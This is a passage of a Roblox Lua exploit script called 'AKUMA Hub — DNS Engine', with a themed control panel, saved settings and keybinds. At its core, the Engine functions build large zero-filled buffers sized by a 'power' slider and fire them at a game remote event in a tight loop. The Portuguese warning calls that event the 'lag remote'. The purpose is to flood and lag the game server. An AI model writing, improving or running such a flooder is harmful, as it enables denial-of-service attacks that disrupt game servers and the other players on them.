			Color3.new(math.clamp(ACCENT.R * 0.65, 0, 1), math.clamp(ACCENT.G * 0.65, 0, 1), math.clamp(ACCENT.B * 0.65, 0, 1)),
			ACCENT,
			ACCENT_2,
			HIGHLIGHT,
		}
		for i, orb in ipairs(themeOrbs) do
			if orb and orb.Parent then
				orb.BackgroundColor3 = orbCols[i] or ACCENT
			end
		end
	end

	Title.TextColor3 = SKY_TEXT
	byline.TextColor3 = DIM
	titleGradient.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0,   ACCENT),
		ColorSequenceKeypoint.new(0.5, ACCENT_2),
		ColorSequenceKeypoint.new(1,   HIGHLIGHT),
	})

	startGradIdle = ColorSequence.new({
		ColorSequenceKeypoint.new(0,   CTRL_BG),
		ColorSequenceKeypoint.new(0.5, ACCENT),
		ColorSequenceKeypoint.new(1,   CTRL_BG),
	})
	startGradActive = ColorSequence.new({
		ColorSequenceKeypoint.new(0,   Color3.new(math.clamp(ACCENT.R * 0.7, 0, 1), math.clamp(ACCENT.G * 0.7, 0, 1), math.clamp(ACCENT.B * 0.7, 0, 1))),
		ColorSequenceKeypoint.new(0.5, ACCENT_2),
		ColorSequenceKeypoint.new(1,   Color3.new(math.clamp(ACCENT.R * 0.7, 0, 1), math.clamp(ACCENT.G * 0.7, 0, 1), math.clamp(ACCENT.B * 0.7, 0, 1))),
	})
	startGradient.Color = Engine.running and startGradActive or startGradIdle
	startStroke.Color = Engine.running and HIGHLIGHT or ACCENT
	if paintActivate then paintActivate() end

	powerRow.BackgroundColor3 = CTRL_BG
	delayRow.BackgroundColor3 = CTRL_BG
	powerLbl.TextColor3 = DIM
	delayLbl.TextColor3 = DIM
	powerInput.TextColor3 = HIGHLIGHT
	delayInput.TextColor3 = HIGHLIGHT
	kbDivider.BackgroundColor3 = ACCENT
	previewBox.BackgroundColor3 = CTRL_BG
	if previewStroke then previewStroke.Color = ACCENT end
	if guiRow and guiRow.fill then guiRow.fill.BackgroundColor3 = ACCENT; guiRow.track.BackgroundColor3 = CTRL_BG end
	if miniRow and miniRow.fill then miniRow.fill.BackgroundColor3 = ACCENT; miniRow.track.BackgroundColor3 = CTRL_BG end

	gValExp.TextColor3 = HIGHLIGHT
	gValMini.TextColor3 = HIGHLIGHT
	gLblColor.TextColor3 = DIM
	gLblExp.TextColor3 = DIM
	gLblMini.TextColor3 = DIM
	if pExpLbl then pExpLbl.TextColor3 = DIM end
	if pMiniLbl then pMiniLbl.TextColor3 = DIM end
	kbTitle.TextColor3 = DIM
	kbLagLbl.TextColor3 = WHITE

	local function recolorBtn(btn, bg)
		if not btn then return end
		btn.BackgroundColor3 = bg or CTRL_BG
		btn.TextColor3 = WHITE
		local st = btn:FindFirstChildOfClass("UIStroke")
		if st then st.Color = ACCENT end
	end

	if guiRow then
		recolorBtn(guiRow.minus, CTRL_BG)
		recolorBtn(guiRow.plus, CTRL_BG)
	end
	if miniRow then
		recolorBtn(miniRow.minus, CTRL_BG)
		recolorBtn(miniRow.plus, CTRL_BG)
	end

	for _, btn in ipairs({ minBtn, lockBtn, guiBtn, powerMinus, powerPlus, delayMinus, delayPlus, kbLagBtn, resetBtn }) do
		if btn then
			recolorBtn(btn, (btn == guiBtn and guiOpen) and ACCENT or CTRL_BG)
		end
	end

	for _, holder in ipairs({ powerRow, delayRow }) do
		if holder then
			local st = holder:FindFirstChildOfClass("UIStroke")
			if st then st.Color = ACCENT end
		end
	end

	for _, d in ipairs(Main:GetDescendants()) do
		if d:IsA("UIStroke") then
			local parentBtn = d.Parent
			local isSwatch = false
			for _, info in ipairs(themeSwatches) do
				if info.btn == parentBtn then isSwatch = true; break end
			end
			if not isSwatch and d ~= mainStroke then
				d.Color = ACCENT
			end
		end
	end
	mainStroke.Color = AVATAR_RING

	for _, shape in ipairs({ previewExp, previewMini }) do
		if shape then
			shape.BackgroundColor3 = NAVY
			local st = shape:FindFirstChildOfClass("UIStroke")
			if st then st.Color = AVATAR_RING end
			for _, ch in ipairs(shape:GetChildren()) do
				if ch:IsA("Frame") and ch.Size.X.Scale > 0.5 then
					ch.BackgroundColor3 = ACCENT
				elseif ch:IsA("Frame") then
					ch.BackgroundColor3 = SKY_TEXT
				end
			end
		end
	end

	if makeLockIcon then makeLockIcon(lockBtn, uiLocked) end
	if updateKeybindButtons then updateKeybindButtons() end
	guiBtn.BackgroundColor3 = guiOpen and ACCENT or CTRL_BG
	paintThemeSwatches()
	if not skipSave then saveConfig() end
end

do
	local n = #THEMES
	local gap = 4
	local size = math.floor((238 - gap * (n - 1)) / n)
	for i, t in ipairs(THEMES) do
		local b = Instance.new("TextButton")
		b.Size = UDim2.fromOffset(size, 26)
		b.Position = UDim2.fromOffset((i - 1) * (size + gap), 1)
		b.BackgroundColor3 = t.accent
		b.Text = ""
		b.AutoButtonColor = false
		b.Selectable = true
		b.ZIndex = 4
		b.Parent = colorRow
		corner(b, 8)
		local st = stroke(b, WHITE, 1, 0.5)
		themeSwatches[i] = { id = t.id, btn = b, stroke = st }
		b.MouseButton1Click:Connect(function()
			applyTheme(t.id)
		end)
	end
end

local function openGui()
	guiOpen = true
	syncContent()
	refreshGui()
	applyLayout(true)
end

local function closeGui()
	guiOpen = false
	syncContent()
	applyLayout(true)
	saveConfig()
end

guiBtn.MouseButton1Click:Connect(function()
	if guiOpen then closeGui() else openGui() end
end)

local function paintActivate()
	if Engine.running then
		StartBtn.Text = "DEACTIVATE"
		startGradient.Color = startGradActive
		startStroke.Color = HIGHLIGHT
		mainStroke.Color = ACCENT_2
	else
		StartBtn.Text = "ACTIVATE"
		startGradient.Color = startGradIdle
		startStroke.Color = ACCENT
		mainStroke.Color = AVATAR_RING
	end
	StartBtn.TextColor3 = WHITE
end

local function powerToBytes(p)
	p = math.clamp(tonumber(p) or POWER_DEFAULT, POWER_MIN, POWER_MAX)
	return math.floor(p * POWER_SCALE)
end

local function buildBuffer(power)
	local n = powerToBytes(power)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.buildCurrent()
	local key = tostring(Engine.power)
	if Engine.cache ~= nil and Engine.cacheKey == key then
		return Engine.cache
	end
	Engine.cache = buildBuffer(Engine.power)
	Engine.cacheKey = key
	return Engine.cache
end

function Engine.fireOnce()
	if not Event or not Event.Parent then resolveEvent() end
	if not Event then return false end
	local payload = Engine.buildCurrent()
	if payload == nil then return false end
	local ok = pcall(function() Event:FireServer(payload) end)
	return ok
end

function Engine.start()
	if Engine.running then return end
	if not resolveEvent() then
		warn("[AKUMA] Remote de lag nao encontrado. Aguarde alguns segundos e tente de novo.")
		return
	end
	Engine.running = true
	paintActivate()
	Engine.thread = task.spawn(function()
		while Engine.running and ALIVE do
			if not Event or not Event.Parent then resolveEvent() end
			if Event then
				pcall(Engine.fireOnce)
				if Engine.delay > 0 then
					task.wait(Engine.delay)
				else
					RunService.Heartbeat:Wait()
				end
			else
				task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	if not Engine.running then return end
	Engine.running = false
	if Engine.thread then
		pcall(task.cancel, Engine.thread)
		Engine.thread = nil
	end
	paintActivate()
end

task.spawn(function()
	for _ = 1, 20 do
		if not ALIVE then return end
		if resolveEvent() then return end
		task.wait(0.5)
	end
end)

local function readPowerBox(box)
	local cleaned = box.Text:gsub("[^%d%.]", "")
	local n = tonumber(cleaned)
	n = math.clamp(n or Engine.power or POWER_DEFAULT, POWER_MIN, POWER_MAX)
	n = roundTo(n, 1)
	box.Text = string.format("%.1f", n)
	Engine.power = n
	saveConfig()
	return n
end

local function readDelayBox(box)
	local cleaned = box.Text:gsub("[^%d%.]", "")
	local n = tonumber(cleaned)
	n = math.clamp(n or Engine.delay or DELAY_DEFAULT, DELAY_MIN, DELAY_MAX)
	n = roundTo(n, 3)
	box.Text = string.format("%.3f", n)
	Engine.delay = n
	saveConfig()
	return n
end

powerInput.FocusLost:Connect(function() readPowerBox(powerInput) end)
delayInput.FocusLost:Connect(function() readDelayBox(delayInput) end)

powerMinus.MouseButton1Click:Connect(function()
	local n = roundTo(math.clamp(Engine.power - POWER_STEP, POWER_MIN, POWER_MAX), 1)
	Engine.power = n
	powerInput.Text = string.format("%.1f", n)
	saveConfig()
end)
powerPlus.MouseButton1Click:Connect(function()
	local n = roundTo(math.clamp(Engine.power + POWER_STEP, POWER_MIN, POWER_MAX), 1)
	Engine.power = n
	powerInput.Text = string.format("%.1f", n)
	saveConfig()
end)
delayMinus.MouseButton1Click:Connect(function()
	local n = roundTo(math.clamp(Engine.delay - DELAY_STEP, DELAY_MIN, DELAY_MAX), 3)
	Engine.delay = n
	delayInput.Text = string.format("%.3f", n)
	saveConfig()
end)
delayPlus.MouseButton1Click:Connect(function()
	local n = roundTo(math.clamp(Engine.delay + DELAY_STEP, DELAY_MIN, DELAY_MAX), 3)
	Engine.delay = n
	delayInput.Text = string.format("%.3f", n)
	saveConfig()
end)

function saveConfig()
	pcall(function()
		if writefile then
			writefile(CONFIG_FILE, HttpService:JSONEncode({
				Power = Engine.power,
				Delay = Engine.delay,
				MainPosition = {
					XScale = Main.Position.X.Scale,
					XOffset = Main.Position.X.Offset,
					YScale = Main.Position.Y.Scale,
					YOffset = Main.Position.Y.Offset
				},
				Collapsed = isCollapsed,
				Locked = uiLocked,
				GuiSize = guiScale,
				MiniSize = miniScale,
				ToggleLagKey = keybinds.toggleLag.Name,
				Theme = currentTheme,
			}))
		end
	end)
end

local function loadConfig()
	if not (readfile and isfile and isfile(CONFIG_FILE)) then return end
	local ok, saved = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
	if not (ok and type(saved) == "table") then return end
	if type(saved.MainPosition) == "table" then
		local p = saved.MainPosition
		Main.Position = UDim2.new(p.XScale or 0.5, p.XOffset or -W/2, p.YScale or 0.5, p.YOffset or -H/2)
	end
	if type(saved.Power) == "number" then
		Engine.power = roundTo(math.clamp(saved.Power, POWER_MIN, POWER_MAX), 1)
	end
	if type(saved.Delay) == "number" then
		Engine.delay = roundTo(math.clamp(saved.Delay, DELAY_MIN, DELAY_MAX), 3)
	end
	if type(saved.Locked) == "boolean" then
		uiLocked = saved.Locked
		makeLockIcon(lockBtn, uiLocked)
	end
	if type(saved.GuiSize) == "number" then
		guiScale = clampScale(saved.GuiSize, GUI_MIN, GUI_MAX)
	end
	if type(saved.MiniSize) == "number" then
		miniScale = clampScale(saved.MiniSize, MINI_MIN, MINI_MAX)
	end
	if type(saved.ToggleLagKey) == "string" then
		local k = Enum.KeyCode[saved.ToggleLagKey]
		if k then keybinds.toggleLag = k end
	end
	if type(saved.Collapsed) == "boolean" then
		isCollapsed = saved.Collapsed
	end
	if type(saved.Theme) == "string" then
		currentTheme = saved.Theme
	end
end

StartBtn.MouseButton1Click:Connect(function()
	if Engine.running then Engine.stop() else Engine.start() end
end)

lockBtn.MouseButton1Click:Connect(function()
	uiLocked = not uiLocked
	makeLockIcon(lockBtn, uiLocked)
	saveConfig()
end)

minBtn.MouseButton1Click:Connect(function()
	if guiOpen then
		closeGui()
		return
	end
	isCollapsed = not isCollapsed
	syncContent()
	applyLayout(true)
	saveConfig()
end)

UIS.InputBegan:Connect(function(input, gpe)
	if not ALIVE then return end
	if rebinding then
		local isKey = input.UserInputType == Enum.UserInputType.Keyboard
		local isPad = input.UserInputType.Name:sub(1, 7) == "Gamepad"
		if isKey then
			if UIS:GetFocusedTextBox() then return end
			if input.KeyCode == Enum.KeyCode.Escape then
				cancelRebind()
			elseif input.KeyCode ~= Enum.KeyCode.Unknown then
				applyRebind(rebinding, input.KeyCode)
			end
		elseif isPad and rebinding == "toggleLag" and input.KeyCode ~= Enum.KeyCode.Unknown and not input.KeyCode.Name:find("Thumbstick") then
			if input.KeyCode == Enum.KeyCode.ButtonB then
				cancelRebind()
			else
				applyRebind(rebinding, input.KeyCode)
			end
		end
		return
	end

	if UIS:GetFocusedTextBox() then return end

	if input.KeyCode == keybinds.toggleLag then
		if Engine.running then Engine.stop() else Engine.start() end
	end
end)

local function makeDrag(handle, target)
	local dragging, dragStart, startPos
	handle.InputBegan:Connect(function(input)
		if uiLocked then return end
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = target.Position
		end
	end)
	UIS.InputChanged:Connect(function(input)
		if not dragging then return end
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			local d = input.Position - dragStart
			target.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	UIS.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			if dragging then
				dragging = false
				saveConfig()
			end
		end
	end)
end
makeDrag(header, Main)

gui.Destroying:Connect(function()
	saveConfig()
	ALIVE = false
	Engine.stop()
end)

ENV.AKUMAStop = function()
	ALIVE = false
	Engine.stop()
	pcall(function() gui:Destroy() end)
end

loadConfig()
powerInput.Text = string.format("%.1f", Engine.power)
delayInput.Text = string.format("%.3f", Engine.delay)
paintActivate()
applyTheme(currentTheme, true)
updateKeybindButtons()
refreshGui()
syncContent()
applyLayout(false)

_G.__AxeDnsLagger = Engine

print("AKUMA Hub — DNS Engine | POWER/DELAY | Cores GUI")